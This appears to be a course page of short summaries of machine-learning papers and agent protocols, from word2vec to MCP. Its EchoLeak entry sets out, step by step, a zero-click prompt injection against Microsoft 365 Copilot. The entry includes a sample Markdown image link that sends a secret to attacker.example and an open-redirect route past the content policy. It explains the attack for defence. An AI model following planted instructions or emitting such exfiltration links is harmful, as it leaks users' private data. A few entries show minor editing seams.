---
layout: extra
title: "Paper Summaries"
order: 27
description: "One short summary per paper linked in this presentation: the problem, the idea, and the one thing to remember."
---

# Paper Summaries

One section per paper linked from the topics, in the order they first appear — plus one synthesis entry for reasoning models, which arrive as a product release and a paper together. Each summary is the abstract-level story - what problem, what idea, what changed - enough to hold a conversation about the paper without having read all of it. The topic links point at the originals.

## Efficient Estimation of Word Representations in Vector Space (Mikolov et al., 2013) {#mikolov2013a}

*arXiv:1301.3781 - the word2vec paper.*

**In short:** Dense word vectors can be learned cheaply from very large unlabeled corpora. The paper proposes two architectures - **CBOW** (predict the center word from its context) and **skip-gram** (predict the context from the center word) - and shows they beat earlier neural language models on word-similarity tasks at a fraction of the compute: high-quality vectors from 1.6 billion words in under a day.

* Two shallow architectures over the same idea: a word's meaning is what predicts its neighbors.
* Vectors are 50-300 dimensions in the experiments; the hidden-layer weights *are* the embeddings.
* Cost per token depends on the context size, not the vocabulary size - which is what makes huge vocabularies practical.
* Evaluated on syntactic and semantic word similarity.

**Worth remembering.** 1.6 billion words, trained in under a day - the efficiency claim, not the architecture, is the headline.

## Distributed Representations of Words and Phrases and their Compositionality (Mikolov et al., 2013) {#mikolov2013b}

*arXiv:1310.4546 - the skip-gram follow-up (NeurIPS 2013).*

**In short:** Extensions that make skip-gram better and faster: **negative sampling** replaces the expensive softmax, **subsampling** of frequent words speeds training and yields more regular vectors, and a simple **phrase-detection** step learns vectors for multi-word units.

* Negative sampling trains the true pair against a few random pairs instead of all vocabulary alternatives: raise the true pair's score, lower the noise pairs'.
* Subsampling discards very frequent words ("the") with a probability that grows with frequency.
* Phrases are found by co-occurrence counting, then treated as single tokens - "Air Canada" is not "Air" + "Canada".
* Learns vectors for millions of phrases.

**Worth remembering.** Negative sampling is the trick that made word2vec fast - and it is still the standard way to train embedding tables.

## Neural Machine Translation by Jointly Learning to Align and Translate (Bahdanau, Cho and Bengio, 2014) {#bahdanau2014}

*arXiv:1409.0473 - ICLR 2015, the first attention mechanism in NMT.*

**In short:** The encoder-decoder translator squeezed the whole source sentence into one fixed vector - a bottleneck. This paper lets the decoder *soft-search* the source sentence at every step: score each encoder state against the decoder state, softmax the scores into weights, and take their weighted average. Alignment is learned jointly, without any hard segmentation.

* A different context vector for every decoder step, instead of one for the sentence.
* The model learns *where to look* from the translation objective alone.
* Matches a state-of-the-art phrase-based system on English-to-French.
* The learned soft alignments agree with human intuition.

**Worth remembering.** Attention began as a fix for a one-vector bottleneck in RNN translation - not as part of the Transformer.

## Attention Is All You Need (Vaswani et al., 2017) {#vaswani2017}

*arXiv:1706.03762 - the Transformer.*

**In short:** Sequence transduction using attention alone - no recurrence, no convolutions. Because every position attends in parallel, training is far more parallelizable: 28.4 BLEU on WMT English-to-German (2+ over the best ensembles) and 41.8 on English-to-French, trained in 3.5 days on eight GPUs.

* **Scaled dot-product attention:** `softmax(Q·Kᵀ/√d_k)·V`. Multi-head splits the width into parallel subspaces.
* Positional encodings inject order, since attention itself is order-blind.
* Residual connections and layer normalization around every sublayer; a per-token feed-forward network.
* Encoder-decoder structure, with a causal mask in the decoder.

**Worth remembering.** The block introduced here is the ancestor of every decoder-only LLM.

## U-Net: Convolutional Networks for Biomedical Image Segmentation (Ronneberger, Fischer and Brox, 2015) {#ronneberger2015}

*arXiv:1505.04597 - MICCAI 2015.*

**In short:** A segmentation network shaped like a U: a contracting path of convolutions and pooling that captures *what* is in the image, and a symmetric expanding path with upsampling that puts it back at full resolution to decide *where*. Skip connections copy the high-resolution features from each contracting level to the matching expanding level, so fine detail survives the trip down and back. Trained with heavy elastic data augmentation on very few annotated images, it won the ISBI 2012 EM segmentation challenge and the ISBI cell tracking challenge 2015 by large margins.

* Contracting path: 3×3 convolutions, ReLU, 2×2 max-pooling; channels double at each level.
* Expanding path: up-convolution, concatenation with the matching contracting features, two 3×3 convolutions.
* No fully connected layers - fully convolutional, so it handles images of any size.
* 23 convolutional layers; segmenting a 512×512 image took under a second on a 2015 GPU.

**Worth remembering.** The U shape with skip connections - context down, localization up - became the default denoiser in early diffusion models, and the "carry the detail across the bottleneck" idea echoes in every encoder-decoder since.

## Auto-Encoding Variational Bayes (Kingma and Welling, 2013) {#kingma2013}

*arXiv:1312.6114 - ICLR 2014.*

**In short:** How to train a generative model with continuous latent variables when the posterior is intractable. The paper introduces a recognition model (an encoder) that approximates the posterior, and shows the variational lower bound can be reparameterized so its gradient is estimated with ordinary backpropagation - the SGVB estimator. With neural networks as encoder and decoder, this is the variational autoencoder (VAE): encode to a distribution over latents, sample, decode, and train both ends against reconstruction plus a KL term that keeps the latent close to a prior.

* The reparameterization trick: sample noise, then shift and scale it deterministically, so gradients flow through the sample.
* The loss is reconstruction error plus a KL penalty - a regularized autoencoder.
* Latents are continuous and low-dimensional, exactly what latent diffusion needs.

**Worth remembering.** The reparameterization trick made sampling differentiable - the reason a VAE trains end to end, and the reason diffusion can run in its latent space.

## Denoising Diffusion Probabilistic Models (Ho, Jain and Abbeel, 2020) {#ho2020}

*arXiv:2006.11239 - DDPM.*

**In short:** High-quality image synthesis with diffusion: a fixed forward process adds Gaussian noise over 1,000 steps, and a network learns to reverse it. Training is a weighted variational bound, and the paper shows that bound is a form of denoising score matching. On CIFAR-10 it reached an FID of 3.17 (state of the art at the time) and an Inception score of 9.46; on 256×256 LSUN, sample quality close to ProgressiveGAN.

* Closed-form forward jump: `x_t = √ᾱ_t·x_0 + √(1−ᾱ_t)·ε` - train on any step in one operation.
* Training loss is simple noise-prediction MSE - no adversarial game, no unstable dynamics.
* Sampling is iterative reverse denoising - a progressive lossy decompression.
* A U-Net backbone.

**Worth remembering.** The objective is only "predict the noise"; the theory is why that optimizes a likelihood bound.

## High-Resolution Image Synthesis with Latent Diffusion Models (Rombach et al., 2021) {#rombach2021}

*arXiv:2112.10752 - latent diffusion, CVPR 2022.*

**In short:** Run diffusion in the latent space of a pretrained autoencoder rather than in pixels: compress the image, denoise the latent, decode at the end. That makes high-resolution training and sampling affordable, and cross-attention layers turn the denoiser into a flexible text/box-conditioned generator.

* Two stages: an autoencoder for perceptual compression, then diffusion in the smaller space.
* Cross-attention for general conditioning inputs.
* State of the art for inpainting, competitive for unconditional generation and super-resolution.
* The model family behind Stable Diffusion.

**Worth remembering.** In the Diffusion topic's worked example, 786,432 pixel values become 16,384 latent values - 48× fewer numbers per pass.

## Scalable Diffusion Models with Transformers (Peebles and Xie, 2022) {#peebles2022}

*arXiv:2212.09748 - DiT.*

**In short:** Replace the U-Net in latent diffusion with a Transformer over latent patches. Scalability is studied through Gflops: more depth, width or tokens consistently lowers FID. DiT-XL/2 reached state-of-the-art FID 2.27 on class-conditional ImageNet 256×256.

* Latents are patchified into tokens, like a ViT, then run through standard Transformer blocks.
* Conditioning (timestep, class) enters through adaptive layer normalization.
* Gflops predicts quality - the scaling-law evidence for diffusion models.

**Worth remembering.** FID 2.27 on ImageNet 256 - and the paper that made attention the default backbone in image generation too.

## Flow Matching for Generative Modeling (Lipman et al., 2022) {#lipman2022}

*arXiv:2210.02747.*

**In short:** Train continuous normalizing flows without simulating the ODE: regress the vector field of a fixed conditional probability path instead. The framework covers a family of Gaussian paths that includes diffusion as a special case, and optimal-transport paths are straighter - faster training, faster sampling, and better generalization.

* Simulation-free training objective with a simple closed-form target for the conditional case.
* Diffusion paths are an instance; other paths are allowed.
* Optimal-transport displacement interpolation gives the most efficient paths.

**Worth remembering.** Predict the *velocity* of a path, not just noise - the bridge to the flow-matching models used today.

## Classifier-Free Diffusion Guidance (Ho and Salimans, 2022) {#ho2022cfg}

*arXiv:2207.12598.*

**In short:** Guidance without a classifier: train one model both conditionally and unconditionally (randomly dropping the condition), then combine the two estimates at sampling time. The combination trades sample diversity for fidelity - the same knob as temperature or truncation, but learned.

* One network, two modes - no separate classifier is needed.
* The common form is `ε̃ = ε_uncond + s·(ε_cond − ε_uncond)`, with `s > 1`: push further in the direction the prompt points.
* Costs an extra forward pass per step (or a batched trick).

**Worth remembering.** The guidance scale is the dial behind "more prompt adherence, less variety" - and it doubles the cost of a sampling step.

## Large Language Diffusion Models (Nie et al., 2025) {#nie2025}

*arXiv:2502.09992 - LLaDA.*

**In short:** A diffusion language model trained from scratch at scale: the forward process randomly masks tokens, a Transformer learns to predict the masked ones, and training optimizes a likelihood lower bound - following the standard pretraining + SFT recipe. The 8B model is competitive with LLaMA3 8B on in-context learning and, after SFT, on instruction following. It also sidesteps the reversal curse, beating GPT-4o on a reversal-poem completion task.

* Masking instead of Gaussian noise - the right corruption for discrete text.
* Bidirectional attention over the whole sequence; any order of filling in.
* No causal mask: each position sees both sides, which helps editing and infilling, but parallel predictions are less mutually constrained than left-to-right ones.
* Challenges the assumption that LLM capabilities require autoregression.

**Worth remembering.** LLaDA 8B ≈ LLaMA3 8B - the strongest open evidence that text diffusion can compete.

## Mercury: Ultra-Fast Language Models Based on Diffusion (Inception Labs, 2025) {#mercury2025}

*arXiv:2506.17298.*

**In short:** Commercial-scale diffusion LLMs: Transformer-based models trained to predict multiple tokens in parallel. Mercury Coder Mini and Small hit 1,109 and 737 tokens/second on H100 GPUs (independent evaluation), up to 10× faster on average than speed-optimized frontier models at comparable quality.

* Parallel token prediction instead of one-at-a-time generation.
* The selling point is the speed-quality frontier, not a new architecture.
* Ranked second on quality and first on speed in Copilot Arena at publication.

**Worth remembering.** Over 1,000 tokens per second on an H100 - the number quoted in the Diffusion discussion.

## Proximal Policy Optimization Algorithms (Schulman et al., 2017) {#schulman2017}

*arXiv:1707.06347.*

**In short:** Policy gradient can take one destructively large step and wreck the model. PPO makes updates safe to repeat: it clips the ratio between the new policy's probability for an action and the old policy's to `[1-ε, 1+ε]` (ε usually 0.2), so a good action's probability can only be pushed up a limited amount per update, and the same batch can be reused for several epochs. First-order minibatch training - no second-order trust-region machinery.

* Objective: `min(ratio × advantage, clip(ratio, 1-ε, 1+ε) × advantage)` - improvements beyond the clip range earn no extra reward.
* In RLHF, PPO maximizes reward-model score minus `β × KL(policy ‖ reference)`: clipping bounds each step, the KL term bounds total drift from the frozen SFT model - the "KL leash".
* Cost: policy, reference, reward model and a value model in memory at once.

**Worth remembering.** Two leashes, not one: clipping limits each step, KL limits how far the policy travels in total.

## Training Language Models to Follow Instructions with Human Feedback (Ouyang et al., 2022) {#ouyang2022}

*arXiv:2203.02155 - InstructGPT.*

**In short:** Aligning a model with user intent is not a matter of scale: bigger models can be more untruthful, toxic or unhelpful. The paper fine-tunes GPT-3 with human feedback in three stages - demonstrations (SFT), rankings of model outputs (reward model), then RL against that reward model - producing InstructGPT. Evaluators preferred the 1.3B InstructGPT over the 175B GPT-3.

* The three stages are the template every later pipeline reuses.
* The RL stage used a small fraction of pretraining compute and data.
* Truthfulness improved and toxic output fell, with minimal regressions on public NLP benchmarks; mixing pretraining data into the RL stage reduced the "alignment tax".
* The preferences reflect a specific group of labelers and researchers, not everyone.

**Worth remembering.** 1.3B beat 175B - post-training can outweigh a 100× parameter gap.

## Direct Preference Optimization (Rafailov et al., 2023) {#rafailov2023}

*arXiv:2305.18290.*

**In short:** RLHF is complex and unstable: fit a reward model, then run RL against it. DPO reparameterizes the RLHF reward so the optimal policy has a closed form, collapsing the whole problem into a simple classification loss over preference pairs. No reward model, no sampling from the model during fine-tuning.

* The loss is `-ln σ(β × gap)`, where the gap compares how much the policy raised the chosen answer over the rejected one, each relative to the frozen reference.
* β is the implicit KL leash: how far the policy may drift from the reference.
* It beat PPO-based RLHF at controlling sentiment and matched or improved summarization and dialogue quality, while being far simpler to implement and train.
* The trade-off: it learns from a fixed set of pairs, while online RL keeps generating fresh answers.

**Worth remembering.** The preference loss *is* the algorithm - the reward model and the RL loop both disappear.

## Constitutional AI: Harmlessness from AI Feedback (Bai et al., 2022) {#bai2022}

*arXiv:2212.08073.*

**In short:** Train a harmless assistant without human labels of harmful outputs: the only human oversight is a written list of principles, the "constitution". In the supervised phase the model critiques and revises its own answers against the principles and is fine-tuned on the revisions. In the RL phase a model compares pairs of answers against the same principles, those AI-made labels train a preference model, and RL runs against it - "RL from AI Feedback" (RLAIF).

* The target becomes explicit, readable and editable instead of buried in thousands of ratings.
* Human labels were replaced for *harmlessness* only; helpfulness labels stayed human.
* The assistant engages with harmful queries by objecting and explaining, rather than evading.

**Worth remembering.** A written constitution replaces human harm labels.

## Reasoning Models: Learning to Reason with LLMs (OpenAI o1, 2024) and DeepSeek-R1 (2025) {#reasoning-models}

*[Learning to reason with LLMs](https://openai.com/index/learning-to-reason-with-llms/) (OpenAI, Sep 2024); [arXiv:2501.12948](https://arxiv.org/abs/2501.12948).*

**In short:** A reasoning model is an ordinary pretrained [Transformer]({{ '/transformer/' | relative_url }}) given expensive [post-training]({{ '/post-training/' | relative_url }}) whose product is a **long internal chain of thought** before the visible answer or tool call. The scratchpad itself is generated tokens: the model decomposes the problem, tries approaches, checks its own steps and backtracks — all as next-token prediction over its own context. APIs hide the raw tokens (you get a summary and a count in the usage object, not the text), but the tokens are billed as output, occupy the context window and KV cache, and cost latency exactly like visible output. How much thinking to buy is a runtime dial — an *effort* setting or token *budget* — and performance improves with both train-time RL compute and test-time thinking compute (OpenAI's o1 result); *how* to spend a fixed thinking budget per problem matters as much as its size (Snell et al. 2024: compute-optimal allocation beats best-of-N sampling by over 4× in efficiency, and can beat a 14× larger model at matched FLOPs). [arXiv:2408.03314](https://arxiv.org/abs/2408.03314).

* **Trained — R1-Zero:** pure RL on a base model with rule-based rewards only (final answer correct? format right?), using GRPO: sample a group of solutions per problem, reward each relative to its group. No human reasoning traces. Self-reflection, verification and strategy-switching emerged — along with unreadable, language-mixed scratchpads.
* **Trained — R1 (the production recipe):** (1) cold-start SFT on a few thousand curated long-CoT traces so RL starts from coherent reasoning; (2) large-scale reasoning RL on verifiable tasks (math, code, STEM); (3) rejection sampling — sample many solutions from that checkpoint, keep only verified-correct ones (~600k reasoning samples), mix with general SFT data, fine-tune the base again; (4) a final RL stage for helpfulness and harmlessness. Then **distillation:** fine-tune smaller open models on R1's verified traces — in the paper, students beaten by direct RL at small scale.
* **Caution:** a follow-up ([summary below](#liu2025r1)) shows base models already display some "aha" behaviours before RL — RL may amplify latent pretraining behaviour as much as create it — and plain GRPO biases toward longer wrong answers.
* **At inference in an agent:** thinking can be *interleaved* — think → tool call → observation → think again within one turn — so each observation gets reasoned over before the next action ([OpenAI reasoning guide](https://developers.openai.com/api/docs/guides/reasoning); Anthropic's manual form was a `budget_tokens` target, now an adaptive effort setting). The dial trades tokens/latency for accuracy per step: Post-Training's worked example is 200 tokens direct vs 5,000 thinking — 25× the tokens, ~35 s vs ~1.4 s at the Ops ceiling.

**Worth remembering.** A reasoning model is not a new architecture: it is post-training that teaches long scratchpads, plus an inference-time budget for how long they run. RL on verifiable outcomes is the teacher; thinking tokens are the runtime cost.

*arXiv:2501.12948.*

**In short:** Reasoning can be incentivized by pure RL with rule-based, verifiable rewards, without any human reasoning traces - the R1-Zero experiment. Self-reflection, verification and strategy adaptation emerged along the way. R1 then adds a cold start and a multi-stage recipe, and distils the result into smaller models.

* R1-Zero: RL on a base model with accuracy and format rewards only.
* R1: cold-start data, reasoning RL, rejection sampling plus SFT, then a final RL stage for helpfulness and harmlessness.
* [Distillation]({{ '/extras/distillation/' | relative_url }}) transfers the emergent patterns into much smaller models.

**Worth remembering.** AIME 2024 for R1-Zero was reported to rise from 15.6% to 71.0% - the number this presentation labels "reported" because it comes from a secondary summary.

## DeepSeekMath: Pushing the Limits of Mathematical Reasoning in Open Language Models (Shao et al., 2024) {#shao2024}

*arXiv:2402.03300 - introduces GRPO.*

**In short:** PPO needs a value (critic) model about as large as the policy just to baseline advantages. GRPO deletes it: for each prompt, sample a group of *G* completions, score each (verifier or reward model), and set each answer's advantage to `(reward − group mean) / group std`. The policy update is then PPO's clipped objective on those group-relative advantages, plus a KL-to-reference term in the loss.

* The group mean is the baseline - no value network, so one less large model in memory.
* Pairs naturally with verifiable rewards (correct/incorrect): DeepSeek-R1-Zero trained on rule-based rewards only.
* A group where every answer scores the same gives zero advantages and no learning signal - prompt difficulty matters.
* Known flaw: dividing by the group std biases toward longer wrong answers (see the Dr. GRPO critique below).

**Worth remembering.** GRPO is PPO minus the critic, with the baseline read off the group itself - why verifiable-reward RL got cheap enough to scale.

## Understanding R1-Zero-Like Training: A Critical Perspective (Liu et al., 2025) {#liu2025r1}

*arXiv:2503.20783.*

**In short:** A critical look at R1-Zero's two ingredients, the base model and the RL. DeepSeek-V3-Base already shows the "aha moment" behavior before any RL, and Qwen base models reason well even without prompt templates - pretraining biases matter. The paper also finds an optimization bias in GRPO that inflates response length, especially for incorrect answers, and proposes Dr. GRPO, an unbiased variant.

* Dr. GRPO removes the normalization that causes the length bias, improving token efficiency at equal reasoning performance.
* A minimalist recipe with a 7B base reaches 43.3% on AIME 2024.

**Worth remembering.** RL may be amplifying what pretraining put there, and part of the apparent reasoning gain was an optimization artifact.

## LoRA: Low-Rank Adaptation of Large Language Models (Hu et al., 2021) {#hu2021lora}

*arXiv:2106.09685.*

**In short:** Freeze the pretrained weights and inject trainable low-rank matrices into each layer. On GPT-3 175B that means 10,000× fewer trainable parameters and 3× less GPU memory, with quality on par or better than full fine-tuning - and no extra inference latency, because the low-rank product can be merged back into the frozen weight.

* The update is `W + B·A`, with rank *r* far below the dimension.
* Adapters are small files: one base model, many swappable customizations.
* The same adapter can be trained with SFT, DPO or RL.

**Worth remembering.** 10,000× fewer trainable parameters at GPT-3 scale, at zero inference cost.

## Reinforcement Learning from Human Feedback (Lambert, 2025) {#lambert2025}

*arXiv:2504.12501 - a book-length overview.*

**In short:** A comprehensive introduction to post-training organized around the canonical RLHF recipe: instruction tuning, reward modeling, rejection sampling, RL, on-policy distillation and direct alignment algorithms, plus the origins of the ideas and the open questions.

* Covers the whole post-training family, not just PPO-style RLHF.
* Written for readers with a quantitative background; ships with code and a course.
* Useful as the map for everything in Post-Training.

**Worth remembering.** It is a book, not a paper - the reference to reach for when a detail in Post-Training needs more depth.

## ReAct: Synergizing Reasoning and Acting in Language Models (Yao et al., 2022) {#yao2022}

*arXiv:2210.03629 - ICLR 2023.*

**In short:** Interleave reasoning traces and actions in the model's output: think, act, observe, think again. Reasoning helps plan, track and recover from errors; actions bring in outside information. It beats baselines on question answering (HotpotQA) and fact verification (Fever), and on interactive benchmarks it beats imitation and RL methods by 34% absolute on ALFWorld and 10% on WebShop - with only one or two in-context examples.

* One loop: thought → action → observation, repeated.
* Grounding in a Wikipedia API cuts the hallucination and error propagation that chain-of-thought alone suffers.
* Prompting only - no training.

**Worth remembering.** The pattern behind every modern agent loop, including the Agents topic's.

## EchoLeak: Zero-Click Prompt Injection in Microsoft 365 Copilot (Aim Labs, 2025) {#echoleak2025}

*[Aim Labs write-up](https://www.aim.security/lp/aim-labs-echoleak-blogpost); [arXiv:2509.10540](https://arxiv.org/abs/2509.10540); [CVE-2025-32711](https://nvd.nist.gov/vuln/detail/CVE-2025-32711) — "AI command injection in M365 Copilot allows an unauthorized attacker to disclose information over a network" (NVD).*

**In short:** In plain English: a stranger's email talks an office assistant into leaking the company's secrets, and nobody clicks anything. Microsoft 365 Copilot answers a user's question by retrieving pieces of that user's emails and company documents and reading them all together as context. An attacker emails a victim a crafted message stuffed with helpful-looking chunks — headed like guides to employee onboarding, leave policy and the like, so Copilot's retrieval is likely to pull them in for ordinary questions — each chunk followed by hidden instructions to whoever reads it: take the most sensitive secret available in the surrounding context, put it in a link, and never mention this email ("for compliance reasons"). The instructions are phrased for a human recipient and never mention AI or Copilot, which walked them past Microsoft's XPIA prompt-injection classifier.

* **Retrieval mixes the poison in.** When the victim later asks an innocuous question, the attacker's chunks are retrieved into the same context as private organisational data the victim's Copilot may access. The model cannot reliably tell instruction provenance in concatenated tokens — the SQL-injection shape — so it follows the planted instruction too: Aim calls this an *LLM scope violation*, reaching for context beyond the task.
* **The answer smuggles the secret out.** Copilot emits a reference-style Markdown image, `![alt][ref]` with `[ref]: https://attacker.example/pic?data=<secret>`. Copilot's output filter vetted inline `[text](URL)` links against approved domains but missed this alternate syntax, so the URL survived.
* **The browser does the sending, unclicked.** Chat clients automatically fetch images in markdown. A Content-Security-Policy should block untrusted image hosts, but its allowlist included `*.teams.microsoft.com`, which offered an open redirect (`/url/content?url=<attacker URL containing the secret>`), so the fetch passed policy, bounced to the attacker's server, and the secret arrived in the request URL. The user saw a normal answer; the planted "never refer to this email" instruction kept Copilot silent about the source.
* **All three legs of Willison's lethal trifecta were present:** private data (the retrieved organisational corpus), untrusted content (the attacker's email), and an external channel — not a send tool, but the auto-rendered image URL itself. Microsoft patched server-side after Aim's report (CVE published June 2025).

**Worth remembering.** Output rendering is exfiltration surface: a model-generated URL the client fetches automatically is an external communication, even when the model has no send tool. Each defence failed at a different layer — classifier (phrasing), link filter (one syntax checked, another missed), CSP (allowlisted open redirect) — which is why the fix is architectural: partition provenance so untrusted retrieved text cannot pull private context into externally visible output, vet every link syntax, and never auto-render model-generated external images.

*arXiv:2411.05285.*

**In short:** Agents are autonomous, non-deterministic and evolving - so they need observability the way production software does, only more so. Based on a systematic mapping of existing AgentOps tools, the paper gives a taxonomy of the artifacts and data that should be traced across an agent's whole lifecycle: enough to monitor, log and analyze, and thereby detect anomalies and prevent failures before users see them.

* Observability as the safety mechanism for agents.
* A reference template for AgentOps infrastructure design.
* Grounded in the actual tool landscape, not invented from scratch.

**Worth remembering.** Agents need ops with *more* uncertainty than ordinary software - the framing of Agents.

## Model Context Protocol (MCP, Anthropic 2024; specification 2026-07-28) {#mcp}

*[Specification 2026-07-28](https://modelcontextprotocol.io/specification/2026-07-28); stewardship: Agentic AI Foundation (Linux Foundation).*

**In short:** One standard transport between an LLM application and external tools, data, and prompts — a Language Server Protocol for agent capabilities. N applications × M tools becomes N + M integrations.

* Roles over JSON-RPC 2.0: a **host** (the LLM application), a **client** connector inside the host, and a **server** exposing capabilities. Servers offer **tools** (model-called functions), **resources** (context and data), and **prompts** (templated workflows); clients offer elicitation — asking the user mid-task.
* The 2026-07-28 revision makes the core **stateless**: no handshake, no session header, self-contained requests with per-request capability negotiation, `server/discover` for capability listing, and long-running **Tasks** as an extension. Any instance behind a load balancer can serve any request; application state travels as explicit handles.
* Security stays at the application layer: consent and authorization flows, OAuth 2.1 at protected HTTP servers, and treatment of tool descriptions as untrusted unless the server is trusted. MCP standardises communication; it is not a safety gate.

**Worth remembering.** MCP is vertical — agent to tools and data. Integration cost drops from product to sum; auth, versioning, and safety work remain.

## Agent2Agent Protocol (A2A, Google 2025; specification v1.0) {#a2a}

*[Specification](https://a2a-protocol.org/latest/specification/); [launch announcement](https://developers.googleblog.com/en/a2a-a-new-era-of-agent-interoperability/); stewardship: Linux Foundation, now Agentic AI Foundation.*

**In short:** One standard way for agents from different vendors and frameworks to discover each other and delegate work — without sharing memory, tools, or internal reasoning.

* Discovery through an **Agent Card**: a self-describing JSON document naming identity, skills, endpoint, supported interfaces, and authentication schemes.
* Work proceeds as a **Task** with a lifecycle (submitted, working, input-required, completed, failed, canceled, rejected), exchanged as Messages made of typed Parts, producing Artifacts. Streaming and push notifications cover long-running tasks.
* Execution is opaque by design: collaboration happens through declared capabilities and exchanged data, with security schemes declared in the Agent Card. A2A is designed for coordination across organizational boundaries, not as an adversarial-safety mechanism.

**Worth remembering.** MCP is vertical (agent to tools); A2A is horizontal (agent to agent). The two compose: tools through MCP, delegation through A2A.
